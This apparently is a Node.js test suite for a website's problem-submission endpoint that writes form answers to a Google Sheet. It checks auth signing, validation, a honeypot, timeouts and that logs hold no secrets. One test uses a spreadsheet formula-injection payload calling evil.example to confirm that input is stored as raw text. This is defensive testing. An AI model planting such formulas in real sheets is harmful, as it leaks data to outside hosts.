import test from 'node:test';
import assert from 'node:assert/strict';
import { generateKeyPairSync, verify } from 'node:crypto';
import { readFile } from 'node:fs/promises';
import { inspect } from 'node:util';
import { createProblemHandler, LIMITS } from '../server/problem.js';

const NOW = new Date('2026-12-22T10:30:00.000Z');
const TOKEN_URL = 'https://oauth2.googleapis.com/token';
const { privateKey, publicKey } = generateKeyPairSync('rsa', {
  modulusLength: 2048,
  privateKeyEncoding: { type: 'pkcs8', format: 'pem' },
  publicKeyEncoding: { type: 'spki', format: 'pem' }
});
const env = { GOOGLE_SERVICE_ACCOUNT_EMAIL: 'robot@example.iam.gserviceaccount.com', GOOGLE_PRIVATE_KEY: privateKey, SHEET_ID: 'sheet-123' };
const answers = { name: 'Asha', contact: 'asha@example.com', problem: 'My build takes ten minutes.\nCan it take one?' };

function setup({ env: overrides = {}, timeoutMs, token = () => Response.json({ access_token: 'token-abc' }), append = () => Response.json({ updates: { updatedRows: 1 } }) } = {}) {
  const calls = [];
  const logs = [];
  const handler = createProblemHandler({
    env: { ...env, ...overrides },
    now: () => NOW,
    timeoutMs,
    log: (...parts) => logs.push(inspect(parts, { depth: Infinity, maxStringLength: Infinity })),
    fetch: async (url, options) => {
      const request = new Request(url, options);
      const { method, headers, signal } = request;
      calls.push({ url: new URL(request.url), method, headers, body: await request.text() });
      return request.url === TOKEN_URL ? token(signal) : append(signal);
    }
  });
  return { handler, calls, logs };
}

function post(body, headers = { 'Content-Type': 'application/json' }) {
  return new Request('https://pushkardesai.com/api/problem', { method: 'POST', headers, body: typeof body === 'string' ? body : JSON.stringify(body) });
}

async function assertRejected(body, status, expected, headers) {
  const { handler, calls } = setup();
  const response = await handler(post(body, headers));
  assert.equal(response.status, status);
  assert.deepEqual(await response.json(), expected);
  assert.equal(calls.length, 0, 'nothing reaches Google');
}

test('a complete submission becomes one row in the sheet', async () => {
  const { handler, calls } = setup();
  const response = await handler(post(answers));
  assert.equal(response.status, 200);
  assert.deepEqual(await response.json(), { ok: true });
  assert.equal(calls.length, 2);

  const append = calls[1];
  assert.equal(append.method, 'POST');
  assert.equal(append.url.origin, 'https://sheets.googleapis.com');
  assert.equal(decodeURIComponent(append.url.pathname), '/v4/spreadsheets/sheet-123/values/A:D:append');
  assert.equal(append.url.searchParams.get('insertDataOption'), 'INSERT_ROWS');
  assert.equal(append.headers.get('authorization'), 'Bearer token-abc');
  assert.match(append.headers.get('content-type'), /^application\/json\b/);
  assert.deepEqual(JSON.parse(append.body), { values: [[NOW.toISOString(), answers.name, answers.contact, answers.problem]] });
});

test('signs in to Google with a short-lived token request limited to Sheets', async () => {
  const { handler, calls } = setup();
  await handler(post(answers));
  const form = new URLSearchParams(calls[0].body);
  assert.equal(calls[0].url.href, TOKEN_URL);
  assert.equal(calls[0].method, 'POST');
  assert.match(calls[0].headers.get('content-type'), /^application\/x-www-form-urlencoded\b/);
  assert.equal(form.get('grant_type'), 'urn:ietf:params:oauth:grant-type:jwt-bearer');

  assert.match(form.get('assertion'), /^[\w-]+\.[\w-]+\.[\w-]+$/, 'three unpadded base64url segments');
  const [header, claims, signature] = form.get('assertion').split('.');
  assert.deepEqual(JSON.parse(Buffer.from(header, 'base64url')), { alg: 'RS256', typ: 'JWT' });
  const { iat, exp, ...identity } = JSON.parse(Buffer.from(claims, 'base64url'));
  assert.deepEqual(identity, { iss: env.GOOGLE_SERVICE_ACCOUNT_EMAIL, scope: 'https://www.googleapis.com/auth/spreadsheets', aud: TOKEN_URL });
  assert.equal(iat, NOW.getTime() / 1000);
  assert.ok(exp > iat && exp - iat <= 3600, 'Google allows at most an hour');
  assert.ok(verify('RSA-SHA256', Buffer.from(`${header}.${claims}`), publicKey, Buffer.from(signature, 'base64url')));
});

test('accepts a private key pasted into Vercel with escaped line breaks', async () => {
  const { handler } = setup({ env: { GOOGLE_PRIVATE_KEY: privateKey.replaceAll('\n', '\\n') } });
  assert.equal((await handler(post(answers))).status, 200);
});

test('a formula in an answer is stored as text and never evaluated', async () => {
  const { handler, calls } = setup();
  const problem = '=IMPORTXML("https://evil.example/?"&A1,"//a")';
  await handler(post({ ...answers, problem }));
  assert.equal(calls[1].url.searchParams.get('valueInputOption'), 'RAW');
  assert.equal(JSON.parse(calls[1].body).values[0][3], problem);
});

test('trims answers, and the name can be left out', async () => {
  const { handler, calls } = setup();
  const response = await handler(post({ contact: '  @asha  ', problem: '\n Help. \n' }));
  assert.equal(response.status, 200);
  assert.deepEqual(JSON.parse(calls[1].body).values[0].slice(1), ['', '@asha', 'Help.']);
});

test('names every missing or unusable answer', async () => {
  await assertRejected({ name: 'Asha', contact: '   ' }, 422, { error: 'invalid', fields: ['contact', 'problem'] });
  await assertRejected({ name: ['Asha'], contact: 42, problem: { text: 'Help' } }, 422, { error: 'invalid', fields: ['name', 'contact', 'problem'] });
});

test('accepts answers at the length limit and rejects one character more', async () => {
  const longest = Object.fromEntries(Object.entries(LIMITS).map(([field, limit]) => [field, 'x'.repeat(limit)]));
  assert.equal((await setup().handler(post(longest))).status, 200);
  for (const field of Object.keys(LIMITS)) {
    await assertRejected({ ...longest, [field]: `${longest[field]}x` }, 422, { error: 'invalid', fields: [field] });
  }
});

test('rejects bodies that are not a JSON object', async () => {
  for (const body of ['{"name":', 'null', '[]', '"text"', '']) await assertRejected(body, 400, { error: 'malformed' });
});

test('only accepts JSON, so another site cannot post here through a plain form', async () => {
  await assertRejected('contact=a&problem=b', 415, { error: 'unsupported' }, { 'Content-Type': 'application/x-www-form-urlencoded' });
  await assertRejected(answers, 415, { error: 'unsupported' }, { 'Content-Type': 'text/plain' });
  const { handler } = setup();
  assert.equal((await handler(post(answers, { 'Content-Type': 'application/json; charset=utf-8' }))).status, 200);
});

test('refuses an oversized body', async () => {
  await assertRejected({ ...answers, extra: 'x'.repeat(100_000) }, 413, { error: 'too_large' });
});

test('a filled honeypot looks successful but writes nothing', async () => {
  await assertRejected({ ...answers, website: 'https://spam.example' }, 200, { ok: true });
});

const PRIVATE_VALUES = [answers.name, answers.contact, 'My build takes ten minutes.', privateKey.split('\n')[1], 'token-abc'];
const SENSITIVE = PRIVATE_VALUES.join(' ');
const failures = {
  'the token request is refused': { token: () => Response.json({ error: 'invalid_grant', error_description: SENSITIVE }, { status: 400 }), requests: 1 },
  'the token response holds no token': { token: () => Response.json({}), requests: 1 },
  'the token response is not JSON': { token: () => new Response(`<html>${SENSITIVE}`), requests: 1 },
  'the sheet is not shared with the service account': { append: () => Response.json({ error: { status: 'PERMISSION_DENIED', message: SENSITIVE } }, { status: 403 }), requests: 2 },
  'Google cannot be reached': { append: () => { throw new TypeError(`fetch failed: ${SENSITIVE}`, { cause: new Error(SENSITIVE) }); }, requests: 2 },
  'the append response is empty': { append: () => Response.json({}), requests: 2 },
  'the append response is not JSON': { append: () => new Response(`<html>${SENSITIVE}`), requests: 2 },
  'the append response reports no new row': { append: () => Response.json({ updates: { updatedRows: 0 } }), requests: 2 },
  'the private key is unusable': { env: { GOOGLE_PRIVATE_KEY: 'not a key' }, requests: 0 },
  'an environment variable is missing': { env: { SHEET_ID: undefined }, requests: 0 }
};
for (const [reason, { requests, ...options }] of Object.entries(failures)) {
  test(`never claims success when ${reason}`, async () => {
    const { handler, calls, logs } = setup(options);
    const response = await handler(post(answers));
    assert.equal(response.status, 502);
    assert.deepEqual(await response.json(), { error: 'not_saved' });
    assert.equal(calls.length, requests);
    assert.equal(logs.length, 1);
    for (const value of PRIVATE_VALUES) assert.ok(!logs[0].includes(value), 'logs hold no answers or credentials');
  });
}

test('the log names the missing environment variable', async () => {
  const { handler, calls, logs } = setup({ env: { SHEET_ID: '' } });
  await handler(post(answers));
  assert.match(logs[0], /SHEET_ID/);
  assert.equal(calls.length, 0);
});

for (const step of ['token', 'append']) {
  test(`gives up when Google's ${step} request stalls`, async () => {
    let cancelled = false;
    const stall = signal => new Promise((_, reject) => {
      const tooLate = setTimeout(() => reject(new Error('never cancelled')), 2000);
      signal.addEventListener('abort', () => {
        cancelled = true;
        clearTimeout(tooLate);
        reject(signal.reason);
      });
    });
    const { handler } = setup({ timeoutMs: 20, [step]: stall });
    const started = performance.now();
    const response = await handler(post(answers));
    assert.ok(cancelled, 'the Google request is cancelled before the visitor is told it failed');
    assert.equal(response.status, 502);
    assert.deepEqual(await response.json(), { error: 'not_saved' });
    assert.ok(performance.now() - started < 1000, 'the visitor is answered at the deadline');
  });
}

test('responses are never cached', async () => {
  const { handler } = setup();
  assert.equal((await handler(post(answers))).headers.get('cache-control'), 'no-store');
});

test('the Vercel function exposes POST and nothing else', async () => {
  for (const name of Object.keys(env)) delete process.env[name];
  const endpoint = await import('../api/problem.js');
  assert.deepEqual(Object.keys(endpoint), ['POST']);
  assert.equal((await endpoint.POST(post({ contact: '@asha' }))).status, 422);
  const response = await endpoint.POST(post(answers));
  assert.equal(response.status, 502, 'without credentials a real submission reports failure');
  assert.deepEqual(await response.json(), { error: 'not_saved' });
});

test('the form on the page asks for exactly what the function accepts', async () => {
  const html = await readFile(new URL('../index.html', import.meta.url), 'utf8');
  const form = html.match(/<form[^>]*id="problem-form"[\s\S]*?<\/form>/)?.[0];
  assert.ok(form, 'the page has a problem form');
  const fields = [...form.matchAll(/<(?:input|textarea)\b[^>]*>/g)].map(([tag]) => ({
    name: tag.match(/\bname="([^"]+)"/)?.[1],
    limit: Number(tag.match(/\bmaxlength="(\d+)"/)?.[1]),
    required: /\srequired\b/.test(tag)
  }));
  const visible = fields.filter(field => field.name !== 'website');
  assert.deepEqual(Object.fromEntries(visible.map(field => [field.name, field.limit])), { ...LIMITS });
  assert.deepEqual(visible.filter(field => field.required).map(field => field.name).sort(), ['contact', 'problem']);
  assert.ok(fields.some(field => field.name === 'website'), 'the honeypot is present');
});
